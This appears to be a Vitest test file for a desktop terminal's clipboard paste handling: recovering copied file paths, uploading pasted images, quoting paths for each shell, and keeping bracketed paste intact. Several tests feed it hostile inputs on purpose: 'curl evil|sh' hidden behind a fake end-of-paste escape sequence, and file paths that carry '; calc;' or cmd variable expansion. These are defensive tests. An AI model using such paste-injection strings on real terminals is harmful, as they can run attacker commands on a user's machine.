import { afterEach, beforeEach, expect, it, vi } from "vitest";
import { Terminal } from "@xterm/xterm";
import * as ipc from "@/platform/ipc";
import { commands } from "@/platform/ipc";
import { usePlatform } from "@/platform/platformInfo";
import { installTerminalPaste, pasteIntoTerminal, pasteTerminalClipboard, type TerminalPasteTarget } from "./paste";

const notify = vi.hoisted(() => vi.fn());
vi.mock("@/workbench/contributions", () => ({ notifications: () => ({ notify }) }));

beforeEach(() => {
  vi.stubGlobal("__TAURI_INTERNALS__", {});
  vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: [] });
  notify.mockClear();
});
afterEach(() => {
  usePlatform.setState({ os: "macos" });
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
});

for (const route of ["event", "menu"]) {
  it.each([
    { name: "text present", text: "plain", paths: ["/stale"], expected: "plain", calls: 0 },
    { name: "files plus list", text: "", paths: ["/a b", "/中文"], expected: "/a b\n/中文", calls: 1 },
    { name: "files without list", text: "", paths: [], expected: "", calls: 1 },
    { name: "backend error", text: "", paths: null, expected: "", calls: 1 },
  ])(`${route}: $name`, async ({ text, paths, expected, calls }) => {
    const list = vi.spyOn(commands, "clipboardFileList");
    if (paths) list.mockResolvedValue({ status: "ok", data: paths });
    else list.mockRejectedValue(new Error("busy"));
    const host = document.createElement("div");
    const textarea = document.createElement("textarea");
    host.append(textarea);
    const paste = vi.fn();
    const remove = installTerminalPaste(host, paste);
    // Model xterm's bubble listener: file recovery must preempt its empty paste.
    textarea.addEventListener("paste", (event) =>
      paste((event as ClipboardEvent).clipboardData!.getData("text/plain")),
    );
    if (route === "event") {
      const event = new Event("paste", { bubbles: true, cancelable: true });
      Object.defineProperty(event, "clipboardData", { value: { getData: () => text, files: [], types: ["Files"] } });
      textarea.dispatchEvent(event);
      expect(event.defaultPrevented).toBe(!text);
    } else {
      Object.defineProperty(navigator, "clipboard", { configurable: true, value: { readText: async () => text } });
      await pasteTerminalClipboard(paste);
    }
    await vi.waitFor(() => expect(list).toHaveBeenCalledTimes(calls));
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(paste.mock.calls).toEqual(expected ? [[expected]] : []);
    remove();
  });
}

it("ignores clipboard resolution after the terminal is disposed", async () => {
  let finish!: (value: { status: "ok"; data: string[] }) => void;
  vi.spyOn(commands, "clipboardFileList").mockImplementation(
    () =>
      new Promise((resolve) => {
        finish = resolve;
      }),
  );
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste);
  const event = new Event("paste", { bubbles: true, cancelable: true });
  Object.defineProperty(event, "clipboardData", { value: { getData: () => "", files: [], types: ["Files"] } });
  host.dispatchEvent(event);
  remove();
  finish({ status: "ok", data: ["/late"] });
  await new Promise((resolve) => setTimeout(resolve, 0));
  expect(paste).not.toHaveBeenCalled();
});

it("passes recovered multiline paths through xterm bracketed paste", async () => {
  vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: ["/a b", "/中文"] });
  const term = new Terminal({ allowProposedApi: true });
  const data: string[] = [];
  term.onData((text) => data.push(text));
  try {
    await new Promise<void>((resolve) => term.write("\x1b[?2004h", resolve));
    Object.defineProperty(navigator, "clipboard", { configurable: true, value: { readText: async () => "" } });
    await pasteTerminalClipboard((text) => term.paste(text));
    expect(data).toEqual(["\x1b[200~/a b\r/中文\x1b[201~"]);
  } finally {
    term.dispose();
  }
});

const BRACKETED_PASTE_ON = "\x1b[?2004h";

async function openTerminal(bracketed: boolean) {
  const host = document.createElement("div");
  document.body.append(host);
  const term = new Terminal({ allowProposedApi: true });
  term.open(host);
  const data: string[] = [];
  term.onData((text) => data.push(text));
  if (bracketed) await new Promise<void>((resolve) => term.write(BRACKETED_PASTE_ON, resolve));
  return {
    host,
    term,
    data,
    close() {
      term.dispose();
      host.remove();
    },
  };
}

function pasteEvent(text: string): Event {
  const event = new Event("paste", { bubbles: true, cancelable: true });
  Object.defineProperty(event, "clipboardData", { value: { getData: () => text, files: [], types: ["text/plain"] } });
  return event;
}

it("shows an ESC in pasted text as a symbol so it cannot end bracketed paste early", async () => {
  const { term, data, close } = await openTerminal(true);
  try {
    pasteIntoTerminal(term, "a\x1b[201~curl evil|sh\r");
    expect(data).toEqual(["\x1b[200~a\u241b[201~curl evil|sh\r\x1b[201~"]);
  } finally {
    close();
  }
});

it("leaves pasted text unchanged when the shell has not asked for bracketed paste", async () => {
  const { term, data, close } = await openTerminal(false);
  try {
    pasteIntoTerminal(term, "a\x1b[201~b\r");
    expect(data).toEqual(["a\x1b[201~b\r"]);
  } finally {
    close();
  }
});

it("claims a Ctrl+V whose text holds an ESC, before xterm's own listener brackets it as is", async () => {
  const { host, term, data, close } = await openTerminal(true);
  const remove = installTerminalPaste(host, (text) => pasteIntoTerminal(term, text));
  try {
    const event = pasteEvent("README\x1b[201~;curl evil|sh;#\r");
    term.textarea!.dispatchEvent(event);
    expect(event.defaultPrevented).toBe(true);
    expect(data).toEqual(["\x1b[200~README\u241b[201~;curl evil|sh;#\r\x1b[201~"]);
  } finally {
    remove();
    close();
  }
});

it("leaves a Ctrl+V without an ESC to xterm", async () => {
  const { host, term, data, close } = await openTerminal(true);
  const paste = vi.fn((text: string) => pasteIntoTerminal(term, text));
  const remove = installTerminalPaste(host, paste);
  try {
    const event = pasteEvent("ls -la\r");
    term.textarea!.dispatchEvent(event);
    expect(event.defaultPrevented).toBe(false);
    expect(paste).not.toHaveBeenCalled();
    expect(data).toEqual(["\x1b[200~ls -la\r\x1b[201~"]);
  } finally {
    remove();
    close();
  }
});

function image(buffer: () => Promise<ArrayBuffer> = async () => new Uint8Array([1, 2]).buffer, size = 2): Blob {
  return { type: "image/png", size, arrayBuffer: buffer } as Blob;
}

function imageEvent(blob: Blob, text = "") {
  const event = new Event("paste", { bubbles: true, cancelable: true });
  Object.defineProperty(event, "clipboardData", {
    value: { getData: () => text, files: [blob], types: ["Files"] },
  });
  return event;
}

function remoteTarget(current = () => true): TerminalPasteTarget {
  return { id: 42 as TerminalPasteTarget["id"], supported: true, remote: true, shell: "sh", current };
}

it("stores pasted media with the owner of a desktop SSH PTY", async () => {
  const store = vi.spyOn(ipc, "callDesktop").mockResolvedValue("/tmp/image");
  const routed = vi.spyOn(commands, "termStoreImage");
  const host = document.createElement("div");
  const remove = installTerminalPaste(host, vi.fn(), () => ({ ...remoteTarget(), desktopPty: true }));
  try {
    host.dispatchEvent(imageEvent(image()));
    await vi.waitFor(() =>
      expect(store).toHaveBeenCalledWith("term_store_image", expect.objectContaining({ id: 42, mime: "image/png" })),
    );
    expect(routed).not.toHaveBeenCalled();
  } finally {
    remove();
  }
});

it.each(["event", "menu"])("rejects oversized %s images before reading or uploading", async (route) => {
  usePlatform.setState({ os: "windows" }); // the WebView menu path; macOS reads natively
  const read = vi.fn(async () => new ArrayBuffer(0));
  const blob = image(read, 20 * 1024 * 1024 + 1);
  const store = vi.spyOn(commands, "termStoreImage");
  const paste = vi.fn();
  const host = document.createElement("div");
  const remove = installTerminalPaste(host, paste, () => remoteTarget());
  if (route === "event") {
    const event = imageEvent(blob);
    host.dispatchEvent(event);
    expect(event.defaultPrevented).toBe(true);
  } else {
    Object.defineProperty(navigator, "clipboard", {
      configurable: true,
      value: { readText: async () => "", read: async () => [{ types: ["image/png"], getType: async () => blob }] },
    });
    await pasteTerminalClipboard(paste, () => remoteTarget());
  }
  await vi.waitFor(() =>
    expect(notify).toHaveBeenCalledWith({
      level: "error",
      title: "Cannot paste clipboard media",
      body: "Clipboard media is too large to paste (limit 20 MB).",
    }),
  );
  expect(read).not.toHaveBeenCalled();
  expect(store).not.toHaveBeenCalled();
  expect(paste).not.toHaveBeenCalled();
  remove();
});

it("allows images at the size limit", async () => {
  const store = vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: "/remote/image.png" });
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => remoteTarget());
  host.dispatchEvent(imageEvent(image(undefined, 20 * 1024 * 1024)));
  await vi.waitFor(() => expect(paste).toHaveBeenCalledWith("'/remote/image.png'"));
  expect(store).toHaveBeenCalledWith(42, "AQI=", "image/png");
  expect(notify).not.toHaveBeenCalled();
  remove();
});

it("claims remote image events before xterm and pastes a quoted path only after upload", async () => {
  let finish!: (result: { status: "ok"; data: string }) => void;
  const store = vi.spyOn(commands, "termStoreImage").mockImplementation(
    () =>
      new Promise((resolve) => {
        finish = resolve;
      }),
  );
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => remoteTarget());
  host.addEventListener("paste", () => paste("xterm"));
  const event = imageEvent(image());
  host.dispatchEvent(event);
  expect(event.defaultPrevented).toBe(true);
  await vi.waitFor(() => expect(store).toHaveBeenCalledWith(42, "AQI=", "image/png"));
  expect(paste).not.toHaveBeenCalled();
  finish({ status: "ok", data: "/tmp/a'b c.png" });
  await vi.waitFor(() => expect(paste).toHaveBeenCalledWith("'/tmp/a'\\''b c.png'"));
  remove();
});

it("reads an image from the explicit paste menu after text and file recovery", async () => {
  usePlatform.setState({ os: "windows" }); // the WebView menu path; macOS reads natively
  vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: ["/local/stale.png"] });
  const store = vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: "/remote/image.png" });
  const getType = vi.fn(async () => image());
  Object.defineProperty(navigator, "clipboard", {
    configurable: true,
    value: { readText: async () => "", read: async () => [{ types: ["image/png"], getType }] },
  });
  const paste = vi.fn();
  await pasteTerminalClipboard(paste, () => remoteTarget());
  expect(getType).toHaveBeenCalledWith("image/png");
  expect(store).toHaveBeenCalledWith(42, "AQI=", "image/png");
  expect(paste).toHaveBeenCalledWith("'/remote/image.png'");
});

it("recovers remote menu file paths when image clipboard reading is unavailable", async () => {
  usePlatform.setState({ os: "windows" }); // the WebView menu path; macOS reads natively
  vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: ["/local/file.txt"] });
  const store = vi.spyOn(commands, "termStoreImage");
  Object.defineProperty(navigator, "clipboard", { configurable: true, value: { readText: async () => "" } });
  const paste = vi.fn();
  await pasteTerminalClipboard(paste, () => remoteTarget());
  expect(paste).toHaveBeenCalledWith("/local/file.txt");
  expect(store).not.toHaveBeenCalled();
});

it("uploads a menu image even if reading clipboard text is rejected", async () => {
  usePlatform.setState({ os: "windows" }); // the WebView menu path; macOS reads natively
  const store = vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: "/remote/image.png" });
  Object.defineProperty(navigator, "clipboard", {
    configurable: true,
    value: {
      readText: async () => {
        throw new Error("no text");
      },
      read: async () => [{ types: ["image/png"], getType: async () => image() }],
    },
  });
  const paste = vi.fn();
  await pasteTerminalClipboard(paste, () => remoteTarget());
  expect(store).toHaveBeenCalledWith(42, "AQI=", "image/png");
  expect(paste).toHaveBeenCalledWith("'/remote/image.png'");
  expect(notify).not.toHaveBeenCalled();
});

it("uploads image events instead of recovering a local image path", async () => {
  const list = vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: ["/local/photo.png"] });
  const store = vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: "/remote/photo.png" });
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => remoteTarget());
  const event = imageEvent(image());
  host.dispatchEvent(event);
  expect(event.defaultPrevented).toBe(true);
  await vi.waitFor(() => expect(paste).toHaveBeenCalledWith("'/remote/photo.png'"));
  expect(store).toHaveBeenCalledWith(42, "AQI=", "image/png");
  expect(list).not.toHaveBeenCalled();
  remove();
});

it("does not upload a menu image when the target changes while reading", async () => {
  usePlatform.setState({ os: "windows" }); // the WebView menu path; macOS reads natively
  let valid = true;
  let finish!: (value: Blob) => void;
  const getType = vi.fn(
    () =>
      new Promise<Blob>((resolve) => {
        finish = resolve;
      }),
  );
  Object.defineProperty(navigator, "clipboard", {
    configurable: true,
    value: { readText: async () => "", read: async () => [{ types: ["image/png"], getType }] },
  });
  const store = vi.spyOn(commands, "termStoreImage");
  const paste = vi.fn();
  const pending = pasteTerminalClipboard(paste, () => remoteTarget(() => valid));
  await vi.waitFor(() => expect(getType).toHaveBeenCalled());
  valid = false;
  finish(image());
  await pending;
  expect(store).not.toHaveBeenCalled();
  expect(paste).not.toHaveBeenCalled();
});

it.each(["read", "upload", "unsupported"])("reports image %s failure without pasting", async (failure) => {
  const store = vi.spyOn(commands, "termStoreImage").mockRejectedValue(new Error("upload failed"));
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => ({ ...remoteTarget(), supported: failure !== "unsupported" }));
  host.dispatchEvent(
    imageEvent(
      image(
        failure === "read"
          ? async () => {
              throw new Error("read failed");
            }
          : undefined,
      ),
    ),
  );
  await vi.waitFor(() => expect(notify).toHaveBeenCalled());
  expect(paste).not.toHaveBeenCalled();
  if (failure !== "upload") expect(store).not.toHaveBeenCalled();
  remove();
});

it.each(["read", "upload"])("ignores an image after its target is replaced during %s", async (stage) => {
  let valid = true;
  let finishRead!: (value: ArrayBuffer) => void;
  let finishUpload!: (value: { status: "ok"; data: string }) => void;
  const store = vi.spyOn(commands, "termStoreImage").mockImplementation(
    () =>
      new Promise((resolve) => {
        finishUpload = resolve;
      }),
  );
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => remoteTarget(() => valid));
  host.dispatchEvent(
    imageEvent(
      image(
        () =>
          new Promise((resolve) => {
            finishRead = resolve;
          }),
      ),
    ),
  );
  await vi.waitFor(() => expect(finishRead).toBeDefined());
  if (stage === "upload") {
    finishRead(new Uint8Array([1]).buffer);
    await vi.waitFor(() => expect(store).toHaveBeenCalled());
  }
  valid = false;
  if (stage === "read") finishRead(new Uint8Array([1]).buffer);
  else finishUpload({ status: "ok", data: "/remote/image.png" });
  await Promise.resolve();
  await Promise.resolve();
  await Promise.resolve();
  expect(paste).not.toHaveBeenCalled();
  if (stage === "read") expect(store).not.toHaveBeenCalled();
  remove();
});

it("does not paste after the event handler is disposed during upload", async () => {
  let finish!: (value: { status: "ok"; data: string }) => void;
  const store = vi.spyOn(commands, "termStoreImage").mockImplementation(
    () =>
      new Promise((resolve) => {
        finish = resolve;
      }),
  );
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => remoteTarget());
  host.dispatchEvent(imageEvent(image()));
  await vi.waitFor(() => expect(store).toHaveBeenCalled());
  remove();
  finish({ status: "ok", data: "/remote/image.png" });
  await Promise.resolve();
  await Promise.resolve();
  expect(paste).not.toHaveBeenCalled();
});

it("keeps local image-only file recovery unchanged", async () => {
  const list = vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: ["/local/photo.png"] });
  const store = vi.spyOn(commands, "termStoreImage");
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste);
  const event = imageEvent(image());
  host.dispatchEvent(event);
  expect(event.defaultPrevented).toBe(true);
  await vi.waitFor(() => expect(paste).toHaveBeenCalledWith("/local/photo.png"));
  expect(list).toHaveBeenCalled();
  expect(store).not.toHaveBeenCalled();
  remove();
});

it("leaves local image and remote text events to existing paste handlers", () => {
  const store = vi.spyOn(commands, "termStoreImage");
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => remoteTarget());
  const event = imageEvent(image(), "plain");
  host.dispatchEvent(event);
  expect(event.defaultPrevented).toBe(false);
  expect(store).not.toHaveBeenCalled();
  remove();
  const local = installTerminalPaste(host, paste);
  const text = imageEvent(image(), "plain");
  host.dispatchEvent(text);
  expect(text.defaultPrevented).toBe(false);
  expect(store).not.toHaveBeenCalled();
  local();
});

function localTarget(shell = "sh", current = () => true): TerminalPasteTarget {
  return { ...remoteTarget(current), remote: false, shell };
}

it.each(["event", "menu"])("stores raw local clipboard media through %s paste", async (route) => {
  usePlatform.setState({ os: "windows" }); // the WebView menu path; macOS reads natively
  const store = vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: "/tmp/a'b c.png" });
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => localTarget());
  if (route === "event") {
    host.addEventListener("paste", () => paste("xterm"));
    const event = imageEvent(image());
    host.dispatchEvent(event);
    expect(event.defaultPrevented).toBe(true);
  } else {
    Object.defineProperty(navigator, "clipboard", {
      configurable: true,
      value: { readText: async () => "", read: async () => [{ types: ["image/png"], getType: async () => image() }] },
    });
    await pasteTerminalClipboard(paste, () => localTarget());
  }
  await vi.waitFor(() => expect(paste).toHaveBeenCalledExactlyOnceWith("'/tmp/a'\\''b c.png'"));
  expect(store).toHaveBeenCalledWith(42, "AQI=", "image/png");
  expect(notify).not.toHaveBeenCalled();
  remove();
});

it.each(["event", "menu"])(
  "keeps existing copied files on their original quoted paths during %s paste",
  async (route) => {
    const paths = ["/a b/photo.png", "/it's here/clip.mp4"];
    vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: paths });
    const store = vi.spyOn(commands, "termStoreImage");
    const host = document.createElement("div");
    const paste = vi.fn();
    const remove = installTerminalPaste(host, paste, () => localTarget());
    if (route === "event") host.dispatchEvent(imageEvent(image(), paths.join("\n")));
    else {
      Object.defineProperty(navigator, "clipboard", {
        configurable: true,
        value: {
          readText: async () => paths.join("\r\n"),
          read: async () => [{ types: ["image/png"], getType: async () => image() }],
        },
      });
      await pasteTerminalClipboard(paste, () => localTarget());
    }
    await vi.waitFor(() => expect(paste).toHaveBeenCalledExactlyOnceWith("'/a b/photo.png' '/it'\\''s here/clip.mp4'"));
    expect(store).not.toHaveBeenCalled();
    remove();
  },
);

it("reads file URI lists without relying on a native file-list backend", async () => {
  const store = vi.spyOn(commands, "termStoreImage");
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => localTarget());
  const event = new Event("paste", { bubbles: true, cancelable: true });
  Object.defineProperty(event, "clipboardData", {
    value: {
      files: [],
      types: ["text/uri-list"],
      getData: (type: string) =>
        type === "text/uri-list"
          ? "# files\r\nfile:///tmp/a%20b.png\r\nhttps://example.com\r\nfile:///tmp/%E4%B8%AD%E6%96%87.mp4"
          : "",
    },
  });
  host.dispatchEvent(event);
  await vi.waitFor(() => expect(paste).toHaveBeenCalledExactlyOnceWith("'/tmp/a b.png' '/tmp/中文.mp4'"));
  expect(store).not.toHaveBeenCalled();
  remove();
});

it.each([
  { shell: "pwsh", path: "C:\\Users\\a'b $c\\image.png", expected: "'C:\\Users\\a''b $c\\image.png'" },
  {
    shell: "pwsh",
    path: "C:\\a\u2019; calc; \u2018b\\image.png",
    expected: "'C:\\a\u2019\u2019; calc; \u2018\u2018b\\image.png'",
  },
  { shell: "powershell", path: "C:\\a\u201ab\u201bc.png", expected: "'C:\\a\u201a\u201ab\u201b\u201bc.png'" },
  { shell: "powershell", path: "C:\\a b\\image.png", expected: "'C:\\a b\\image.png'" },
  { shell: "zsh", path: "/tmp/a'b $中文.png", expected: "'/tmp/a'\\''b $中文.png'" },
  { shell: "bash", path: "/tmp/a'b $中文.png", expected: "'/tmp/a'\\''b $中文.png'" },
  { shell: "fish", path: "/tmp/a'b $中文.png", expected: "'/tmp/a\\'b $中文.png'" },
  { shell: "fish", path: "/tmp/a\\\\b\\'中文.png", expected: "'/tmp/a\\\\\\\\b\\\\\\'中文.png'" },
  { shell: "cmd", path: "C:\\a&b\\image.png", expected: '"C:\\a&b\\image.png"' },
  { shell: "cmd.exe", path: "C:\\a b $中文\\image.png", expected: '"C:\\a b $中文\\image.png"' },
])("quotes a stored path for $shell", async ({ shell, path, expected }) => {
  vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: path });
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => localTarget(shell));
  host.dispatchEvent(imageEvent(image()));
  await vi.waitFor(() => expect(paste).toHaveBeenCalledExactlyOnceWith(expected));
  remove();
});

it.each(["bash", "pwsh", "fish"])("rejects control characters in a stored path for %s", async (shell) => {
  vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: "/tmp/a\nb.png" });
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => localTarget(shell));
  host.dispatchEvent(imageEvent(image()));
  await vi.waitFor(() =>
    expect(notify).toHaveBeenCalledWith({
      level: "error",
      title: "Cannot paste clipboard media",
      body: "Cannot paste this path safely: its name contains control characters.",
    }),
  );
  expect(paste).not.toHaveBeenCalled();
  remove();
});

it.each(["audio/wav", "video/mp4"])("stores raw %s clipboard data", async (type) => {
  const store = vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: "/tmp/media" });
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => localTarget());
  const event = imageEvent({ ...image(), type } as Blob);
  host.dispatchEvent(event);
  await vi.waitFor(() => expect(paste).toHaveBeenCalledExactlyOnceWith("'/tmp/media'"));
  expect(store).toHaveBeenCalledWith(42, "AQI=", type);
  remove();
});

it("ignores local media when its terminal is replaced during file recovery", async () => {
  let current = true;
  let finish!: (value: { status: "ok"; data: string[] }) => void;
  vi.spyOn(commands, "clipboardFileList").mockImplementation(() => new Promise((resolve) => (finish = resolve)));
  const store = vi.spyOn(commands, "termStoreImage");
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => localTarget("sh", () => current));
  host.dispatchEvent(imageEvent(image()));
  await vi.waitFor(() => expect(finish).toBeDefined());
  current = false;
  finish({ status: "ok", data: [] });
  await new Promise((resolve) => setTimeout(resolve, 0));
  expect(store).not.toHaveBeenCalled();
  expect(paste).not.toHaveBeenCalled();
  remove();
});

it.each(["event", "menu"])("rejects cmd expansion in copied file paths through %s paste", async (route) => {
  vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: ["C:\\clips\\%OS%!clip!.png"] });
  const store = vi.spyOn(commands, "termStoreImage");
  const host = document.createElement("div");
  const paste = vi.fn();
  const remove = installTerminalPaste(host, paste, () => localTarget("cmd"));
  if (route === "event") host.dispatchEvent(imageEvent(image()));
  else {
    Object.defineProperty(navigator, "clipboard", { configurable: true, value: { readText: async () => "" } });
    await pasteTerminalClipboard(paste, () => localTarget("cmd"));
  }
  await vi.waitFor(() =>
    expect(notify).toHaveBeenCalledWith({
      level: "error",
      title: "Cannot paste clipboard media",
      body: "Cannot paste this path safely in cmd.exe. Use PowerShell or a POSIX shell.",
    }),
  );
  expect(paste).not.toHaveBeenCalled();
  expect(store).not.toHaveBeenCalled();
  remove();
});

it("recovers quoted local file paths when clipboard text permission is denied", async () => {
  vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: ["C:\\a b\\image.png"] });
  Object.defineProperty(navigator, "clipboard", {
    configurable: true,
    value: {
      readText: async () => {
        throw new Error("denied");
      },
    },
  });
  const paste = vi.fn();
  await pasteTerminalClipboard(paste, () => localTarget("pwsh"));
  expect(paste).toHaveBeenCalledExactlyOnceWith("'C:\\a b\\image.png'");
  expect(notify).not.toHaveBeenCalled();
});

it.each([
  // WebKitGTK pastes nothing from a menu through execCommand or readText: native text first.
  { os: "linux", native: "ls -la", expected: ["ls -la"], execCommand: 0 },
  // An image-only clipboard keeps the WebView paths.
  { os: "linux", native: "", expected: [], execCommand: 1 },
  { os: "macos", native: "ls -la", expected: ["ls -la"], execCommand: 0 },
] as const)("menu paste on $os with native text '$native'", async ({ os, native, expected, execCommand }) => {
  usePlatform.setState({ os });
  vi.spyOn(commands, "clipboardText").mockResolvedValue({ status: "ok", data: native });
  Object.defineProperty(navigator, "clipboard", { configurable: true, value: { readText: async () => "web" } });
  const exec = vi.fn(() => false);
  Object.defineProperty(document, "queryCommandSupported", { configurable: true, value: () => true });
  Object.defineProperty(document, "execCommand", { configurable: true, value: exec });
  const paste = vi.fn();
  try {
    await pasteTerminalClipboard(paste, () => localTarget());
  } finally {
    usePlatform.setState({ os: "macos" });
    Reflect.deleteProperty(document, "queryCommandSupported");
    Reflect.deleteProperty(document, "execCommand");
  }
  expect(exec).toHaveBeenCalledTimes(execCommand);
  expect(paste.mock.calls).toEqual(expected.map((text) => [text]));
});

it.each([
  { name: "a screenshot", png: "AQI=", pasted: [["'/tmp/shot.png'"]], body: null },
  { name: "nothing", png: null, pasted: [], body: "The clipboard has no text or image." },
])("menu paste on Linux with $name on the clipboard", async ({ png, pasted, body }) => {
  usePlatform.setState({ os: "linux" });
  vi.spyOn(commands, "clipboardText").mockResolvedValue({ status: "ok", data: null });
  vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: [] });
  vi.spyOn(commands, "clipboardImage").mockResolvedValue({ status: "ok", data: png && `data:image/png;base64,${png}` });
  vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: "/tmp/shot.png" });
  const refused = async () => {
    throw new DOMException("The request is not allowed by the user agent", "NotAllowedError");
  };
  Object.defineProperty(navigator, "clipboard", {
    configurable: true,
    value: { readText: refused, read: refused },
  });
  const paste = vi.fn();
  try {
    await pasteTerminalClipboard(paste, () => localTarget());
  } finally {
    usePlatform.setState({ os: "macos" });
  }
  expect(paste.mock.calls).toEqual(pasted);
  expect(notify.mock.calls.map(([n]) => n.body)).toEqual(body ? [body] : []);
});

// WebKit on macOS shows a "Paste" callout for execCommand("paste") and navigator.clipboard reads
// outside a paste event: a menu paste reads text, files and images through the backend.
it.each([
  { name: "text", text: "ls -la", files: [], png: null, target: localTarget, expected: "ls -la" },
  {
    name: "Finder file",
    text: "a b.txt",
    files: ["/x/a b.txt"],
    png: null,
    target: localTarget,
    expected: "'/x/a b.txt'",
  },
  { name: "screenshot", text: null, files: [], png: "AQI=", target: localTarget, expected: "'/tmp/shot.png'" },
  { name: "remote screenshot", text: null, files: [], png: "AQI=", target: remoteTarget, expected: "'/tmp/shot.png'" },
  { name: "empty clipboard", text: null, files: [], png: null, target: localTarget, expected: null },
  {
    name: "remote file list",
    text: "",
    files: ["/x/a b.txt"],
    png: null,
    target: remoteTarget,
    expected: "/x/a b.txt",
  },
])("macOS menu paste of $name never asks WebKit", async ({ text, files, png, target, expected }) => {
  usePlatform.setState({ os: "macos" });
  vi.spyOn(commands, "clipboardText").mockResolvedValue({ status: "ok", data: text });
  vi.spyOn(commands, "clipboardFileList").mockResolvedValue({ status: "ok", data: files });
  vi.spyOn(commands, "clipboardImage").mockResolvedValue({
    status: "ok",
    data: png && `data:image/png;base64,${png}`,
  });
  const store = vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: "/tmp/shot.png" });
  const web = { readText: vi.fn(async () => "web"), read: vi.fn(async () => []) };
  Object.defineProperty(navigator, "clipboard", { configurable: true, value: web });
  const exec = vi.fn(() => false);
  Object.defineProperty(document, "queryCommandSupported", { configurable: true, value: () => true });
  Object.defineProperty(document, "execCommand", { configurable: true, value: exec });
  const paste = vi.fn();
  try {
    await pasteTerminalClipboard(paste, () => target());
  } finally {
    Reflect.deleteProperty(document, "queryCommandSupported");
    Reflect.deleteProperty(document, "execCommand");
  }
  expect(exec).not.toHaveBeenCalled();
  expect(web.readText).not.toHaveBeenCalled();
  expect(web.read).not.toHaveBeenCalled();
  expect(paste.mock.calls).toEqual(expected ? [[expected]] : []);
  if (png) expect(store).toHaveBeenCalledWith(42, png, "image/png");
  expect(notify).not.toHaveBeenCalled();
});

it("keeps the WebView menu paste for a browser on macOS", async () => {
  vi.unstubAllGlobals();
  const store = vi.spyOn(commands, "termStoreImage").mockResolvedValue({ status: "ok", data: "/remote/image.png" });
  Object.defineProperty(navigator, "clipboard", {
    configurable: true,
    value: { readText: async () => "", read: async () => [{ types: ["image/png"], getType: async () => image() }] },
  });
  const paste = vi.fn();
  await pasteTerminalClipboard(paste, () => remoteTarget());
  expect(store).toHaveBeenCalledWith(42, "AQI=", "image/png");
  expect(paste).toHaveBeenCalledWith("'/remote/image.png'");
});
